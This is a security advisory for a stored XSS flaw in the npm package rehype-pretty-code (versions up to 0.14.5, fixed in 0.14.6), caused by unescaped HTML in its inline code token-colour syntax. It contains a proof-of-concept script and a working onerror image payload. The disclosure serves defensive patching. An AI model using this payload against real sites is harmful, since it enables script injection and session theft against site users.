---
title: 'XSS: inline code token syntax emits unescaped HTML'
summary: Inline code with a {:.class} colour token isn't escaped, so anyone writing the markdown can slip live HTML and script into the page it's rendered on.
ghsa: GHSA-6r88-fhq9-p525
repo: rehype-pretty/rehype-pretty-code
severity: medium
cwes: [CWE-79]
ecosystem: npm
packages:
  - { name: rehype-pretty-code, affected: '<= 0.14.5', patched: 0.14.6 }
fixes:
  - https://github.com/rehype-pretty/rehype-pretty-code/commit/aff7cf815469034b1ab3fd4f356782820e0c3e11
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: atomiks, role: remediation_developer }
timeline:
  - { date: 2026-11-04, event: reported }
  - { date: 2026-11-04, event: patched }
  - { date: 2026-11-04, event: released, note: 0.14.6 }
  - { date: 2026-11-04, event: published }
links:
  - { label: 0.14.6 release notes, url: 'https://github.com/rehype-pretty/rehype-pretty-code/releases/tag/rehype-pretty-code%400.14.6' }
---

## Summary

The inline code token-colour syntax (`` `text{:.className}` ``) builds its HTML by concatenating the code's text into a string and re-parsing it, with no escaping, so any HTML in the text ends up as live markup. The other code paths run the same text through Shiki, which escapes it, so this path is the odd one out. Markdown highlighted with the default options is open to XSS when the code comes from an untrusted author.

## Proof of concept

```js
import { unified } from 'unified';
import remarkParse from 'remark-parse';
import remarkRehype from 'remark-rehype';
import rehypePrettyCode from 'rehype-pretty-code';
import rehypeStringify from 'rehype-stringify';

const md = 'Here: `<img src=x onerror=alert(document.domain)>{:.red}`';

const html = String(
  await unified()
    .use(remarkParse)
    .use(remarkRehype)
    .use(rehypePrettyCode)
    .use(rehypeStringify)
    .process(md)
);

console.log(html);
```

Output (abridged) contains a live element, not escaped text:

```
<span style="color:inherit"><img src="x" onerror="alert(document.domain)"></span>
```

The same payload in plain inline code, or with a language tag (`` `...{:js}` ``), is escaped. Only the `.`-prefixed token form is affected.

## Impact

Any consumer that highlights markdown from an untrusted author (comments, forum posts, profile bios, wiki pages) and doesn't run a sanitiser afterwards gets stored XSS. Putting the sanitiser before rehype-pretty-code doesn't help either, since the raw markup is added back after it runs. From there it's script in the victim's origin, so the usual session theft and actions taken as them.
